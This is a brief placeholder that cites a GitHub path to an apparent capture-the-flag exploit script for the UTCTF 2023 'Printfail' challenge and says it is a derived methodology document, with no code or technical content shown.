- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/UTCTF.2023/pwn/Printfail/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
